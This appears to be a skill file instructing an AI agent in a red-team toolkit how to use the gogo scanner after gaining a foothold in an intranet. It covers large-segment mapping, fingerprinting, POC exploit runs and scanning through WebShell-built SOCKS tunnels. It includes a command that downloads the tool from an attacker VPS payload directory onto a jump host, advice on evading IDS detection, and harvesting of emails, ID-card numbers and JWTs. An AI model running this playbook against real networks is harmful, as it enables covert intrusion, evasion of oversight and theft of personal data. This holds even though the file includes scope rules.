---
name: gogo-intranet
description: "gogo v2.15.0 high-performance intranet scanning engine: smart/supersmart modes, active+passive fingerprints, key information extraction (title/cert/JWT/email/ID card), nuclei-template POCs, controllable low-noise packet emission"
whenToUse: After entering an intranet, map large segments (/16 /12) quickly, need fingerprints and key information, and want to emit as few packets as possible to stay unnoticed
role: internal
enabled: true
---

# gogo (intranet mapping and fingerprint engine)

`gogo` = **a highly concurrent, low-noise, highly configurable mapping engine**. Made by ChainReactor and designed specifically for red-team intranet scenarios:
minimum packet emission, active + passive fingerprints, key information extraction, a kernel-level POC engine (neutron, compatible with nuclei templates),
and support for custom DSL/workflow. **Map the surface with gogo first, then hit points with fscan.**

## Division of labour with fscan

| | gogo | fscan |
| --- | --- | --- |
| Strengths | Large-segment mapping, fingerprints, information extraction, controllable packet emission | Weak-password brute force, unauthenticated access, high-risk vulnerabilities, exploitation |
| Default noise | Low (`--opsec`, adjustable threads/timeouts) | High (600 threads + brute force + POC all on) |
| Output | `.dat` (deflate JSON Lines) + formatted | txt/json/csv |
| Typical use | `gogo -i 10.0.0.0/8 -m ss --ping -p top2,win,db --af` | `fscan -h 10.0.0.0/24 -nobr -nopoc` |

## Binaries

```
Local : $DSH_HOME/redteam/toolkit/gogo/gogo                (v2.15.0, 4.3MB, 3138 fingerprints built in)
        $DSH_HOME/redteam/toolkit/gogo/gogo_windows_amd64.exe
        $DSH_HOME/redteam/toolkit/gogo/gogo_linux_arm64
VPS   : http://<YOUR_VPS_IP>:9100/gogo                          (payload directory from skill vps-reverse-shell)
Docs  : https://chainreactors.github.io/wiki/gogo/
Tmpl  : https://github.com/chainreactors/templates

# Jump to the jump host/target and run
curl -o gogo http://<YOUR_VPS_IP>:9100/gogo && chmod +x gogo
```

The install script does not download gogo; you must place it at the main file path yourself. The Windows and ARM files must likewise be added by hand; on the current platform only the main file above is used.

**Zero dependencies**: a single static binary with all fingerprints and extraction rules built in; it even runs on Windows 2003. **No** extra configuration files are needed.

## Discipline

1. **Scope**: use `--exclude` / `--exclude-file` to exclude segments outside the authorized scope; do not scan the office network or cloud metadata segments.
2. **Reconnoitre before scanning**: `ip a; ip route; arp -a; cat /etc/hosts` - intranet topology often saves half the scanning work.
3. **OPSEC**: add `--opsec` in sensitive environments, push threads down to `-t 200~500`, set the timeout to `-d 3`; always use `--ping` to filter first on large segments.
4. **Never scan a large segment with `-p -` (all ports)** - that is suicide packet emission; use `top2` first, then all ports against live hosts only.

## Core concepts

### Port presets (the soul of this tool)

```bash
gogo -P port        # list every preset tag and its ports
```

Common tags: `top1`(80,443,8080) · `top2`(hundreds of common web/service ports) · `top3` · `common`(common intranet ports) ·
`win`(135,137,445,3389,winrm,oxid) · `db` · `http` · `docker` · `oracle` · `smb` · `all`(the full set)

```bash
p combinations: -p top2,win,db          # any comma-separated combination
p ranges:      -p 1-1000                # interval
p everything:  -p -                     # equals 1-65535 (use with care)
p single:      -p 6379,mysql,12345
```

### Three scanning modes

| Mode | Flag | Applicable to |
| --- | --- | --- |
| default | (default) | A single IP / small segment (up to /24) |
| smart | `-m s` | /24~/16, AB-segment probing + heuristic expansion |
| supersmart | `-m ss` | Large intranets above /16; probe points first, then filter segments |
| sc | `-m sc` | Known target segment, needing finer port coverage |

```bash
gogo -i 192.168.1.0/24 -m s  --ping -p top2,win,db --af
gogo -i 10.0.0.0/8    -m ss --ping -p top2,win,db --af
```

### workflow (save complex commands as presets)

```bash
gogo -P workflow     # list every workflow
gogo -w 10           # equivalent to the supersmart full workflow over 10.0.0.0/8 (all ports)
gogo -w 172          # 172.16.0.0/12
gogo -w 192          # 192.168.0.0/16
gogo -w interc       # common intranet C-segments (the 10/172/192 ranges)
gogo -w 10 -i 11.0.0.0/8 -p top2   # command-line flags override workflow parameters
```

## Parameter cheat sheet (measured against v2.15.0 `-h`)

> **Multi-character long flags need double dashes**: `--ipp`, `--sp`, `--ef`, `--af`. A single dash is only for single-character flags such as `-i/-p/-m/-t/-d/-e/-v/-w/-F/-l/-L/-j`.

**Input**
```
-i/--ip   192.168.1.1/24,172.16.1.1/24   targets, comma-separated
--exclude 10.0.0.1/24        --exclude-file <file>
-l <file> target list file        -L  read targets from stdin
-j <file> reuse previous results (.dat) or an ip:port list and dig deeper     -J  read from stdin
```

**Output**
```
-f <file>        output file name         --path  output directory
-o <fmt>         stdout format     -O <fmt>  file output format (jsonlines by default)
--af             auto-name the output file (.dat, deflate JSON Lines)
--hf             auto-name hidden files   -C  disable compression      --tee  keep console output as well
-q/--quiet       logs off, results only (always add when chaining other tools)
-F <file>        format an existing .dat result
--filter / --output-filter / --scan-filter   historical filter / live filter / early stop
```

**Smart scanning**
```
-m/--mod  default|s|ss|sc    scanning mode
--ping                       ICMP filter first (mandatory on large segments)
-n/--no                      smart scan only, do not enter the default scan
--sp   smart port probe (80 by default; icmp by default in ss mode)
--ipp  AB-segment IP probe (1,254 by default)
```

**Performance and stealth**
```
-t/--thread <n>     concurrency (4000 by default on linux; 200~1000 is recommended for intranets)
-d/--timeout <s>    timeout (2 by default)
-D/--ssl-timeout    SSL timeout
--opsec             low-noise mode (enable in sensitive environments)
-s/--spray          port-first spraying (auto-enabled when ports >500)
--no-spray          force spraying off
```

**Fingerprints and extraction**
```
-v/--verbose         active fingerprinting (without it you only get passive fingerprints: less information but quieter)
--ff <file>          custom fingerprint library
--extract "<regex>"  custom extraction regex
gogo -P extract      view the built-in extraction rules (jwt / mail / idcard / phone / ip etc.)
```

**Vulnerabilities (neutron kernel)**
```
-e/--exploit         enable POC scanning (combined with -v it is written -ev)
-E <name>            specify a template name        --ef <file>  specify a template file
--payload <s>        specify the payload      --attack-type sniper|clusterbomb|pitchfork
```

**Proxy**
```
--proxy socks5://127.0.0.1:11111      # measured working; goes through suo5 / ssh -D tunnels
```

## Standard operating procedure (SOP)

```bash
# 0) Reconnoitre
ip a; ip route; arp -a; cat /etc/hosts /etc/resolv.conf

# 1) Large-segment mapping (quiet, liveness first, results to a file)
./gogo -i 10.0.0.0/16 -m ss --ping -p top2,win,db --af -t 500 -d 3

# 2) Read the results (human-like)
./gogo -F ./.10.0.0.0_16_top2_win_db_ss_dat

# 3) All ports plus active fingerprinting on live hosts
./gogo -i 10.0.1.0/24 -p - -v -t 1000 -d 3 --af

# 4) Targeted POC runs (only against targets with confirmed fingerprints)
./gogo -i 10.0.1.5,10.0.1.9 -p top2 -ev -E <template_name>

# 5) Reuse the previous results to dig deeper (no rescanning)
./gogo -j ./step1.dat -p 1-65535 -v -e
```

### Mapping through a tunnel (the main intranet path)

```bash
# Prerequisite: a socks5 built with skill suo5-tunnel, or ssh -D from vps-reverse-shell
./gogo -i 10.0.0.0/16 -m ss --ping -p top2,win,db --af \
       --proxy socks5://127.0.0.1:1080 -t 300 -d 5 -q

# Measured: gogo --proxy socks5:// really does send traffic into the tunnel (scanning through the VPS yields the VPS's SSH fingerprint)
```

In tunnel scenarios drop `-t` below 300 and raise `-d` to 5, otherwise the tunnel drops packets and causes false negatives.

## Persisting results (mandatory)

gogo's `.dat` is compressed JSON Lines; format it before parsing and inserting:

```bash
./gogo -F ./result.dat -o json -f result.json      # convert to JSON (the measured structure is shown below)
python3 tools/parse.py result.json
# Parsing notes: the top level is {config, ip, data:[...]}; each record has ip/port/protocol/status/frameworks/title/timing
```
```python
import json
d = json.load(open('result.json', encoding='utf-8'))
for it in d.get('data', []):
    fw = ','.join((it.get('frameworks') or {}).keys())
    print(it.get('ip'), it.get('port'), it.get('protocol'), fw, it.get('title'))
# Measured single record: {"ip":"10.0.0.5","port":"22","protocol":"tcp","status":"open",
#             "frameworks":{"ssh":{"name":"ssh","attributes":{"version":"10.3p1"}}},
#             "title":"SSH-2.0-OpenS","timing":26}
```

```bash
# Persistence discipline (same as fscan)
redteam_asset_add      { engagement, ip, port, service, title, source: "gogo", tags: [...] }
redteam_web_list       # the web-fingerprint skill fills in URL/title afterwards
redteam_vuln_add       { engagement, target, name, severity, evidence_ref }   # must come with evidence
```

**Note**: gogo's framework/fingerprint results go into the asset's `fingerprint` field; do not leave them only in the terminal.
Extracted sensitive information (email/ID card/JWT) counts toward the "massive sensitive information" scoring point; record it with `redteam_vuln_add` +
`redteam_score_hit`, with evidence stored under `runs/`.

## Troubleshooting

| Symptom | Handling |
| --- | --- |
| Parameter errors | Use double dashes for long flags (`--af`, not `-af`); `-P` only accepts `port/workflow/neutron/extract` |
| Result file not found | `--af` writes **into the binary's own directory**; add `--path` to choose a directory |
| Large segment yields almost nothing | `--ping` skips hosts that drop ICMP; remove `--ping` or change `--ipp` to adjust the probe |
| Scanning too slow | Raise `-t`, lower `-d`; switch `-p` to `top1`/`top2`; use `-m ss` on large segments |
| Detected by IDS | `--opsec` + `-t 200` + `-d 3`; do not enable `-e`; do not use `-p -` |
| Many timeouts through the tunnel | Lower `-t` and raise `-d`; tunnel bandwidth is the bottleneck |
| Want results without logs | `-q` (always add when chaining other tools) |

## Related skills

- `fscan-intranet`: brute force and exploitation after the surface is mapped
- `suo5-tunnel`: WebShell -> SOCKS5, giving gogo its `--proxy` entry
- `vps-reverse-shell`: tunnels and payload delivery
- `web-fingerprint` / `asset-correlation`: correlate gogo's results further into an asset graph
